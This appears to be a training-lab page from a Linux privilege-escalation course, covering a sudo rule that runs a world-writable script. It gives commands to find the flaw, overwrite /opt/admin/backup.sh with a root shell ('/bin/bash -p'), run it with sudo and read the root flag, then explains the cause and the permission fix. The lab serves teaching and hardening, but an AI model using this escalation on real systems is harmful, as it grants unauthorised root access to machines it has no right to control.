# C03 · Station B — writable sudo script · ★★☆☆

> [[Chapter-03-Overview]] · Previous: [[C03-Station-A-GTFOBins-sudo-find]] · Next: [[C03-Station-C-LD_PRELOAD-env_keep]]
> Host: `target-sudo` · file: `/opt/admin/backup.sh`

Sudo will run this script as root. The sudoers file is locked. The script is not.

## Spot it

```bash
sudo -l
ls -l /opt/admin/backup.sh
```

The rule names `/opt/admin/backup.sh`. The script is mode `0777` or otherwise writable by you.

## Do it

```bash
cat > /opt/admin/backup.sh << 'EOF'
#!/bin/bash
/bin/bash -p
EOF
sudo /opt/admin/backup.sh
id
cat /root/flag.txt
```

## Why

Sudo does not check that the file still says what the admin wrote. It runs the path in the rule, as root. You replaced that file.

## Fix

`chmod 755 /opt/admin/backup.sh` and `chown root:root`. A sudo rule should point at a file only root can change.
